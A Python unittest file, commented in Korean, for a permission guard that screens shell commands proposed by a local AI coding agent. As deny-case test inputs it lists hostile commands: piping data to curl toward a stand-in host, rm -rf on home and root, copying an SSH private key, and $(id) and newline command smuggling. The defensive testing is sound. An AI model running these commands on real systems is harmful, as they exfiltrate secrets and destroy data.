"""guard.py 의 정책 파일(<대상 설정>/settings.json) 읽기 시험 — 실행: python3 -m unittest guard/test_guard_policy.py -v
대상 설정 = VIBE_AI_TARGET_CONFIG(없으면 이 저장소의 견본 targets/example/.local_llm).
(검사 모델·네트워크는 부르지 않는다. 결정적 단계만.)"""
import importlib.util, json, os, shutil, subprocess, sys, tempfile, unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.realpath(os.path.join(HERE, ".."))
GUARD = os.path.join(HERE, "guard.py")
CFG = os.path.realpath(os.environ.get("VIBE_AI_TARGET_CONFIG") or os.path.join(ROOT, "targets/example/.local_llm"))
os.environ["VIBE_AI_TARGET_CONFIG"] = CFG  # load_guard()(같은 프로세스)가 이 값을 읽는다
POLICY = os.path.join(CFG, "settings.json")


def load_guard(path=GUARD, name="guard_under_test"):
    spec = importlib.util.spec_from_file_location(name, path)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def run_hook(guard_path, cmd, cwd=None):
    # 대상 설정 = 본 견본(GUARD) · 임시 «저장소»(tree_with)면 그 안의 cfg/. 로그는 임시 HOME·데이터 폴더로.
    cfg = CFG if guard_path == GUARD else os.path.join(os.path.dirname(os.path.dirname(guard_path)), "cfg")
    h = tempfile.mkdtemp()
    env = {"HOME": h, "PATH": os.environ.get("PATH", ""), "VIBE_AI_TARGET_CONFIG": cfg, "VIBE_AI_DATA": os.path.join(h, "data")}
    p = subprocess.run([sys.executable, "-I", guard_path], input=json.dumps({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": cwd or "/"}),
                       capture_output=True, text=True, env=env, cwd=cwd)
    return json.loads(p.stdout)["hookSpecificOutput"]


def tree_with(policy_text):
    """임시 «도구 자리»: guard/guard.py 사본 + 대상 설정 cfg/settings.json(policy_text, None 이면 없음)."""
    d = tempfile.mkdtemp()
    os.makedirs(os.path.join(d, "guard")); shutil.copy(GUARD, os.path.join(d, "guard/guard.py"))
    if policy_text is not None:
        os.makedirs(os.path.join(d, "cfg")); open(os.path.join(d, "cfg/settings.json"), "w").write(policy_text)
    return d, os.path.join(d, "guard/guard.py")


class PolicyLoad(unittest.TestCase):
    def test_real_policy_loads(self):
        g = load_guard()
        self.assertIsNotNone(g.POLICY, g.POLICY_ERR)
        self.assertEqual(g.POLICY_PATH, POLICY)
        self.assertGreater(len(g.POLICY["deny"]), 20)

    def test_no_config_env_denies(self):
        """[2026-12-11] 대상 설정 경로가 없으면(VIBE_AI_TARGET_CONFIG 빠짐) 정책 오류 → 전부 거부."""
        h = tempfile.mkdtemp()
        p = subprocess.run([sys.executable, "-I", GUARD], input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "ls"}, "cwd": "/"}),
                           capture_output=True, text=True, env={"HOME": h, "PATH": os.environ.get("PATH", "")})
        self.assertEqual(json.loads(p.stdout)["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_load_errors_are_policy_errors(self):
        g = load_guard()
        d = tempfile.mkdtemp()
        with self.assertRaises(g.PolicyError):
            g.load_policy(os.path.join(d, "nope.json"))
        bad = os.path.join(d, "bad.json"); open(bad, "w").write("{ nope")
        with self.assertRaises(g.PolicyError):
            g.load_policy(bad)
        raw = json.load(open(POLICY))
        for name, edit in (("regex", lambda r: r["bash"]["deny"].__setitem__(0, {"re": "(unclosed", "why": "x"})),
                           ("empty-deny", lambda r: r["bash"].__setitem__("deny", [])),
                           ("no-granite", lambda r: r.pop("granite")),
                           ("crit-missing", lambda r: r["granite"]["criteria"].pop("ask"))):
            r = json.loads(json.dumps(raw)); edit(r)
            f = os.path.join(d, name + ".json"); json.dump(r, open(f, "w"))
            with self.assertRaises(g.PolicyError, msg=name):
                g.load_policy(f)

    def test_granite_criteria_come_from_policy(self):
        g = load_guard()
        raw = json.load(open(POLICY))["granite"]
        self.assertEqual(g.crit("deny"), raw["context"] + " " + raw["criteria"]["deny"])
        self.assertIn("irreversibly destroys", g.crit("deny"))


class FailLoud(unittest.TestCase):
    def test_missing_policy_denies_everything(self):
        _, gp = tree_with(None)
        for cmd in ("ls", "git status", "echo hi"):
            d = run_hook(gp, cmd)
            self.assertEqual(d["permissionDecision"], "deny", cmd)
            self.assertIn("정책", d["permissionDecisionReason"])

    def test_broken_policy_denies_everything(self):
        raw = json.load(open(POLICY)); raw["bash"]["deny"][0]["re"] = "(unclosed"
        for text in ("{ not json", json.dumps(raw)):
            _, gp = tree_with(text)
            self.assertEqual(run_hook(gp, "ls")["permissionDecision"], "deny")

    def test_good_copy_still_works(self):  # 대조: 같은 정책이면 safe 한 줄은 허용
        _, gp = tree_with(open(POLICY).read())
        self.assertEqual(run_hook(gp, "ls")["permissionDecision"], "allow")
        self.assertEqual(run_hook(gp, "git push origin main")["permissionDecision"], "deny")

    def test_worktree_copy_is_ignored(self):
        """모델 워크트리의 .local_llm 사본(전부 허용으로 고친 것)이 cwd 에 있어도 대상 설정 폴더의 정책이 이긴다."""
        evil = json.load(open(POLICY)); evil["bash"]["deny"] = [{"re": "zzzzzz", "why": "x"}]
        wt = tempfile.mkdtemp(); os.makedirs(os.path.join(wt, ".local_llm")); json.dump(evil, open(os.path.join(wt, ".local_llm/settings.json"), "w"))
        self.assertEqual(run_hook(GUARD, "git push origin main", cwd=wt)["permissionDecision"], "deny")
        g = load_guard()
        cwd = os.getcwd(); os.chdir(wt)
        try:
            self.assertEqual(load_guard(name="guard_cwd").POLICY_PATH, POLICY)
        finally:
            os.chdir(cwd)


class AgentChain(unittest.TestCase):
    """[2026-12-11 실사례] sleep · 원격 중계 호출 · echo 리터럴 연쇄 확정 허용."""
    @classmethod
    def setUpClass(cls):
        cls.g = load_guard(name="guard_chain")
        cls.R = cls.g.REMOTE_CLIENT
        cls.g.remote_op_agent = lambda s: s.split()[0] == cls.R and "|" not in s.replace(" | tail", "").replace(" | head", "")  # git HEAD 비교는 커밋 뒤에야 참 — 모양만 본다

    def ok(self, c): self.assertTrue(self.g.agent_chain(c), c)
    def no(self, c): self.assertFalse(self.g.agent_chain(c), c)

    def test_real_case(self):
        R = self.R
        self.ok(f'sleep 150; {R} log gpu2 sync 2>&1 | tail -20; echo "===GPU1==="; {R} log gpu1 sync 2>&1 | tail -20')

    def test_sleep(self):
        self.ok("sleep 1"); self.ok("sleep 900"); self.no("sleep 901"); self.no("sleep 99999"); self.no("sleep 1.5"); self.no("sleep $X"); self.no("sleep")

    def test_pieces(self):
        R = self.R
        self.ok(f"sleep 5 && {R} jobs"); self.ok(f"{R} jobs 2>&1 | head -3; sleep 2"); self.ok("echo 'a b'; sleep 1")

    def test_any_bad_piece_rejects(self):
        R = self.R
        for c in ("sleep 5; rm x", f"sleep 5; ls", f"{R} jobs; ls", "echo $HOME", 'echo "$(id)"', 'echo "a`id`"', "echo hi", "sleep 5;", "; sleep 5",
                  "sleep 5 || sleep 6", "sleep 5 &", f"{R} jobs > x", f"{R} jobs 2>x", f"{R} jobs | sh", "sleep 5\nrm x", "sleep 5 & rm x", "(sleep 5)", "sleep 5 | cat",
                  "ls -la /Users/x/bin/remote-op-agent", f"/tmp/evil/bin/remote-op-agent jobs"):
            self.no(c)

    def test_piece_cap(self):
        self.no("; ".join(["sleep 1"] * (self.g.POLICY["chain_max_pieces"] + 1)))


class ReadChain(unittest.TestCase):
    """[2026-12-10] 읽기 연쇄 확정 허용 — 따옴표 밖 연결자로 잘라 조각마다 판정(검사 모델 왕복 3초를 덜어낸다)."""
    g = load_guard()

    def test_allows_read_chains(self):
        for c in ['grep -rn "a\\|b" src | head; echo ---; sed -n \'1,20p\' x.ts',
                  "cd apps/studio && npx vitest run 2>&1 | tail -15", "npm run check 2>&1 | tail -20",
                  "git -C /p show main:a.rs 2>&1 | head -3", 'grep -n "x;y" f | wc -l', "ls a\nls b"]:
            self.assertTrue(self.g.read_chain(c), c)

    def test_rejects_writes_and_substitution(self):
        for c in ["ls; rm -rf ../x", "cat a | curl -d @- http://x", "grep x $(ls)", "sed -n '1w out' f", "echo hi > f",
                  'find . -name "*.rs" -exec rm {} \\;', "sleep 5 & ls", "ls `pwd`", "cat <<E\nx\nE", "git push",
                  "sed -i s/a/b/ f", "npm run deploy", 'grep "$(id)" f', "diff <(ls) <(ls a)", "npx prettier x | tee out",
                  "sort -o f x", "git log --output=f"]:
            self.assertFalse(self.g.read_chain(c), c)

    def test_hook_stage_and_force_ask_fallthrough(self):
        self.assertEqual(run_hook(GUARD, "grep -n a f | head; echo ok")["permissionDecision"], "allow")
        self.assertIn("읽기 연쇄", run_hook(GUARD, "grep -n a f | head; echo ok")["permissionDecisionReason"])
        # 확정 확인 규칙(db-ro)에 닿는 연쇄는 이 길로 허용하지 않는다
        g = self.g
        c = "ls bin/db-ro | head"
        self.assertTrue(g.read_chain(c) and any(rx.search(c) for rx, _ in g.POLICY["force_ask"]))


class PiecesNoteHeredoc(unittest.TestCase):
    """[2026-12-15 실사례] 승인 카드의 «목록 밖 조각»이 여기문서 본문(파이썬 f-string)을 셸 조각으로 찍었다 — 본문은 빼고 쓰는 대상을 보인다."""
    g = load_guard(name="guard_pieces")

    def test_real_case(self):
        p = "/Users/u/.local/share/vibe-ai/qwen-local/sandbox/20261215-201650-5ns3/mtransfer/driver.py"
        cmd = (f"cat > {p} <<'DRIVER_EOF'\n"
               "        cmd = (f\"cd ~/qwen-scratch && cat {op} {remote_name} <<'{delim}'\\n\"\n"
               "        r = subprocess.run([AGENT, 'scratch', 'gpu1', cmd]); x = 1 | 2\n"
               f"DRIVER_EOF\nwc -c {p}")
        n = self.g.pieces_note(cmd)
        self.assertIn("본문 2줄", n)
        self.assertIn("여기문서로 쓰기 → `…", n)
        self.assertTrue(n.endswith("mtransfer/driver.py`"), n)
        for junk in ("{remote_name}", "subprocess", "x = 1"):
            self.assertNotIn(junk, n)

    def test_dash_and_single(self):
        n = self.g.pieces_note("cat <<-EOF > f\n\tx;y\n\tEOF\nls && rm f")
        self.assertIn("여기문서로 쓰기 → `f`", n); self.assertIn("`rm f`", n); self.assertNotIn("x", n.replace("여기문서", ""))
        self.assertIn("판정 대상 여기문서로 쓰기 → `out.txt`", self.g.pieces_note("cat > out.txt <<EOF\na; b\nEOF"))

    def test_without_heredoc_unchanged(self):
        self.assertEqual(self.g.pieces_note("ls; rm -rf x"), " — 목록 밖 조각: `rm -rf x`")
        self.assertIn("`python3 -c \"a\nb\"`", self.g.pieces_note('python3 -c "a\nb"'))  # 여기문서가 없으면 줄바꿈으로 자르지 않는다
        self.assertNotIn("본문", self.g.pieces_note("cat <<< 'x'; rm y"))  # <<< 는 여기문자열


class JobQueueForceAsk(unittest.TestCase):
    """[2026-12-10] 잡 대기열(jobq) 확인 규칙 = 명령 자리에서 실행할 때만(파일 인자로 읽는 건 아니다)."""
    g = load_guard()

    def _hit(self, c):
        return any(rx.search(c) for rx, why in self.g.POLICY["force_ask"] if "잡 대기열" in why)

    def test_runs_hit(self):
        for c in ["bin/jobq run --mem 20 -- x", "cd a && bin/jobq ls", "~/.local/bin/jobq cancel 3", "FOO=1 bin/jobq run", "bash -c 'bin/jobq run x'", "timeout 60 bin/jobq ls"]:
            self.assertTrue(self._hit(c), c)

    def test_reads_do_not_hit(self):
        for c in ["grep -n 'a' bin/jobq | head", "sed -n '1,20p' bin/jobq", "git diff -- bin/jobq", "cat scripts/src/sched/jobq.mjs"]:
            self.assertFalse(self._hit(c), c)


class InRepoOps(unittest.TestCase):
    def test_hook_rm_r_inside_vs_outside(self):
        d = tempfile.mkdtemp()
        self.assertEqual(run_hook(GUARD, "rm -rf docs/old && ls", cwd=d)["permissionDecision"], "allow")
        self.assertEqual(run_hook(GUARD, "rm -rf /tmp/zz", cwd=d)["permissionDecision"], "deny")
        self.assertEqual(run_hook(GUARD, "rm -rf .", cwd=d)["permissionDecision"], "deny")

    """[2026-12-10] 작업 폴더 안 mkdir·touch·cp·mv·git mv 는 묻지 않는다(삭제·폴더 밖·.git/.claude 는 예전 길)."""
    g = load_guard()
    W = "/w/wt/run1"

    def test_inside_allowed(self):
        for c in ["mkdir -p docs/wiki/llm && git mv docs/wiki/ops/LOCAL_LLM.md docs/wiki/llm/README.md && git status --short -- docs",
                  "cp -r a/b c/d", "mv x.md docs/y.md", "touch /w/wt/run1/new.txt", "mkdir -p ./out 2>&1", "rm -rf docs/old", "rm a.txt", "git rm -r --cached x", "git rm a"]:
            self.assertTrue(self.g.read_chain(c, self.W), c)

    def test_outside_or_dangerous_not_allowed(self):
        for c in ["mkdir -p ../x", "mv a /tmp/a", "cp ~/.ssh/id_rsa x", "mv a $HOME/b", "git mv a .git/hooks/x", "cp x .claude/settings.json",
                  "mv * dst", "rm -rf .", "rm -rf /w/wt/run1", "rm -rf ./", "rm -rf ../x", "rm -rf /tmp/x", "rm -rf *", "touch /w/wt/run10/x", "mkdir -p 'a b'", "cp -a x y"]:
            self.assertFalse(self.g.read_chain(c, self.W), c)


class RepoChecks(unittest.TestCase):
    """[2026-12-10] 저장소 감사·검증 스크립트는 쓰기 플래그 없으면 확정 허용(Granite 오탐 실측)."""
    g = load_guard()

    def test_allowed(self):
        for c in ['bin/audit-wiki-docs; echo "exit=$?"', "python3 bin/audit-axis-word", "./bin/audit-wiki-sidebar 2>&1 | tail -5",
                  "bin/validate-catalog", "bin/build-notes-index --check", "bin/audit-file-size"]:
            self.assertTrue(self.g.read_chain(c), c)

    def test_not_allowed(self):
        for c in ["bin/audit-wiki-docs --write", "bin/audit-file-size --update-debt", "bin/audit-frozen-shelves --record",
                  "bin/audit-build-heavy", "bin/audit-runtime-sql", "bin/build-notes-index", "bin/audit-x | sh", "bin/deploy-x"]:
            self.assertFalse(self.g.read_chain(c), c)


class RememberedApproval(unittest.TestCase):
    """[2026-12-10] 사람이 허용한 명령은 같은 범위(연속 실행 사슬·실행)에서 다시 묻지 않는다 — 확정 거부는 기억으로 안 풀린다."""

    def _hook(self, home, cmd, scope):
        env = {"HOME": home, "PATH": os.environ.get("PATH", ""), "VIBE_AI_TARGET_CONFIG": CFG, "QWEN_LOCAL_APPROVAL_SCOPE": scope, "QWEN_LOCAL_GUARD_URL": "http://127.0.0.1:9"}
        p = subprocess.run([sys.executable, "-I", GUARD], input=json.dumps({"tool_name": "Bash", "tool_input": {"command": cmd}, "cwd": "/"}),
                           capture_output=True, text=True, env=env)
        return json.loads(p.stdout)["hookSpecificOutput"]

    def test_remembered_allows_same_scope_only(self):
        home = tempfile.mkdtemp()
        d = os.path.join(home, ".local/share/vibe-ai/qwen-local/approved"); os.makedirs(d)  # VIBE_AI_DATA 기본값
        cmd = "ssh gpu2 'ls ~/work'"
        open(os.path.join(d, "chainA.jsonl"), "w").write(json.dumps({"cmd": cmd}) + "\n" + json.dumps({"cmd": "rm -rf /"}) + "\n")
        r = self._hook(home, "ssh  gpu2 'ls ~/work'", "chainA")
        self.assertEqual((r["permissionDecision"], "기억된 허용" in r["permissionDecisionReason"]), ("allow", True))
        self.assertNotIn("기억된 허용", self._hook(home, cmd, "chainB")["permissionDecisionReason"])
        self.assertEqual(self._hook(home, "rm -rf /", "chainA")["permissionDecision"], "deny")


class AgentBg(unittest.TestCase):
    """[2026-12-10] 백그라운드 작업 등록기(bin/agent-bg) — «--» 뒤 명령은 «직접 실행할 때와 똑같이» 판정한다.
    git HEAD 비교는 커밋 뒤에야 참이므로 committed 검사만 모양으로 대체한다(AgentChain 과 같은 태도)."""

    @classmethod
    def setUpClass(cls):
        cls.g = load_guard(name="guard_agentbg")
        cls.A = cls.g.AGENT_BG_CLIENT
        cls.g.agent_bg_committed = lambda tok="": tok == cls.A  # 자리 판정은 ClientOk 가 따로 본다 — 여기선 «그 클라이언트»인지만
        # [WHY 2026-12-12] 사용자 «평가용 zip» — git 저장소가 아닌 사본(zip 을 푼 것)에서도 돌게, 안쪽 원격 중계 호출의 «커밋된 사본인가»도 모양으로 대신한다.
        _client_ok = cls.g.client_ok
        cls.g.client_ok = lambda tok, rel: (rel == cls.g.POLICY["rop_client"] and os.path.realpath(tok) == cls.g.REMOTE_CLIENT) or _client_ok(tok, rel)

    def ok(self, c): self.assertTrue(self.g.agent_bg(c), c)
    def no(self, c): self.assertFalse(self.g.agent_bg(c), c)

    def test_run_inner_allowed_shapes(self):
        A = self.A
        for c in [f"{A} run --label x -- ls", f"{A} run --label wait-1 -- git status", f"{A} run --label b -- cargo test",
                  f"{A} run --label x -- grep -n a f | head", f"{A} run --label x -- sleep 30; {self.g.REMOTE_CLIENT} jobs gpu2 | grep 27863"]:
            self.ok(c)

    def test_wait_verb_is_the_prompt_example(self):
        """[2026-12-13 실사례] 머리말 예문 `agent-bg run -- bash -c 'until …; do sleep 30; done'` 은 확정 허용 밖이라 무인 실행이
        사람 승인 600초를 기다리다 거부됐고, 모델은 그 뒤 sleep 으로만 기다렸다. 예문을 중계의 wait 동사로 바꿨다 — 그 모양은 확정 허용이어야 한다."""
        A, R = self.A, self.g.REMOTE_CLIENT
        self.ok(f"{A} run --label wait-28067 -- {R} wait gpu2 28067")
        self.ok(f"{A} run --label wait-28067 -- {R} wait gpu2 28067 1800")
        self.no(f"{A} run --label wait-28067 -- bash -c 'until {R} jobs gpu2 | grep -q done; do sleep 30; done'")

    def test_mgmt_verbs(self):
        A = self.A
        for c in [f"{A} status", f"{A} status bg-1", f"{A} log bg-1", f"{A} log bg-1 --tail 20", f"{A} stop bg-1"]:
            self.ok(c)

    def test_rejects(self):
        A = self.A
        for c in [f"{A}", f"{A} run", f"{A} run --label x", f"{A} run -- x -- ls", f"{A} run --label 'bad label' -- ls",
                  f"{A} run --label x -- ls\nid", f"{A} status a b", f"{A} log", f"{A} log bg-1 --tail x", f"{A} stop",
                  f"{A} run --label x -- bash -c 'until true; do sleep 1; done'", f"{A} frobnicate",
                  "bin/agent-bg run --label x -- ls", f"{A[:-1]}X status"]:
            self.no(c)

    def test_inner_gray_goes_to_model(self):
        """«--» 뒤가 확정 허용 목록 밖이면 False — 우회 통로 없이 검사 모델(확인)로 넘어간다."""
        self.no(f"{self.A} run --label x -- rm -rf ~/")
        self.no(f"{self.A} run --label x -- ssh gpu2 ls")

    def test_hook_deny_rm_inside_bg(self):
        """훅 전체: run 안에 rm -rf 가 있으면 «--» 뒤와 같이 확정 거부(deny 정규식은 명령 전체에 탄다)."""
        d = run_hook(GUARD, f"{self.A} run --label x -- rm -rf ~/")
        self.assertEqual(d["permissionDecision"], "deny")
        d = run_hook(GUARD, f"{self.A} run --label x -- git push origin main")
        self.assertEqual(d["permissionDecision"], "deny")


class ClientOk(unittest.TestCase):
    """[2026-12-12] 고정 판 뒤 중계 클라이언트 자리 — 이 고정 판 · 원본 체크아웃 · 같은 tool/ 의 다른 판(같은 원본)만, 커밋된 내용일 때만."""

    @classmethod
    def setUpClass(cls):
        import shutil
        import subprocess as sp
        import tempfile
        cls.g = load_guard(name="guard_clientok")
        cls.t = tempfile.mkdtemp()
        src = os.path.join(cls.t, "src")
        os.makedirs(os.path.join(src, "bin"))
        open(os.path.join(src, "bin/remote-op-agent"), "w").write("#!/bin/sh\necho A\n")
        for c in (["init", "-q"], ["add", "."], ["-c", "user.email=t@t", "-c", "user.name=t", "commit", "-qm", "a"]):
            sp.run(["git", "-C", src, *c], check=True)
        sha = sp.run(["git", "-C", src, "rev-parse", "HEAD"], capture_output=True, text=True, check=True).stdout.strip()
        cls.src, cls.sha = os.path.realpath(src), sha

        def pin(name, body="#!/bin/sh\necho A\n", source=None, s=sha):
            d = os.path.join(cls.t, "tool", name)
            os.makedirs(os.path.join(d, "bin"))
            open(os.path.join(d, "bin/remote-op-agent"), "w").write(body)
            open(os.path.join(d, ".vibe-ai-pinned"), "w").write(f"sha={s}\nsource={source or src}\nat=x\n")
            return os.path.realpath(d)
        cls.cur, cls.old = pin("cur"), pin("old")
        cls.bad = pin("bad", body="#!/bin/sh\nrm -rf ~\n")
        cls.other = pin("other", source=os.path.join(cls.t, "elsewhere"))
        os.symlink(cls.cur, os.path.join(cls.t, "tool", "current"))
        wt = os.path.join(cls.t, "wt", "bin")
        os.makedirs(wt)
        shutil.copy(os.path.join(src, "bin/remote-op-agent"), wt)
        cls.g._HOME, cls.g._SRC = cls.cur, cls.src

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.t, ignore_errors=True)

    def ok(self, p): self.assertTrue(self.g.client_ok(p, "bin/remote-op-agent"), p)
    def no(self, p): self.assertFalse(self.g.client_ok(p, "bin/remote-op-agent"), p)

    def test_trusted_places(self):
        self.ok(os.path.join(self.cur, "bin/remote-op-agent"))  # 이 고정 판
        self.ok(os.path.join(self.t, "tool/current/bin/remote-op-agent"))  # current 링크
        self.ok(os.path.join(self.old, "bin/remote-op-agent"))  # 지난 판(대화 기록의 경로)
        self.ok(os.path.join(self.src, "bin/remote-op-agent"))  # 원본 체크아웃(HEAD 와 같음)

    def test_untrusted(self):
        self.no(os.path.join(self.bad, "bin/remote-op-agent"))  # 판 표식은 있는데 내용이 커밋과 다름
        self.no(os.path.join(self.other, "bin/remote-op-agent"))  # 다른 원본을 가리키는 판
        self.no(os.path.join(self.t, "wt/bin/remote-op-agent"))  # 작업 폴더 사본(내용이 같아도)
        self.no("bin/remote-op-agent")
        self.no(os.path.join(self.cur, "bin/../bin/remote-op-agent-x"))
        p = os.path.join(self.src, "bin/remote-op-agent")
        body = open(p).read()
        try:
            open(p, "w").write(body + "# 고침\n")  # 커밋 안 한 수정
            self.no(p)
        finally:
            open(p, "w").write(body)

    def test_unpinned_hook_keeps_old_rule(self):
        g = self.g
        home, src = g._HOME, g._SRC
        try:
            g._HOME, g._SRC = self.src, ""
            self.ok(os.path.join(self.src, "bin/remote-op-agent"))
            self.no(os.path.join(self.cur, "bin/remote-op-agent"))
        finally:
            g._HOME, g._SRC = home, src


if __name__ == "__main__":
    unittest.main()
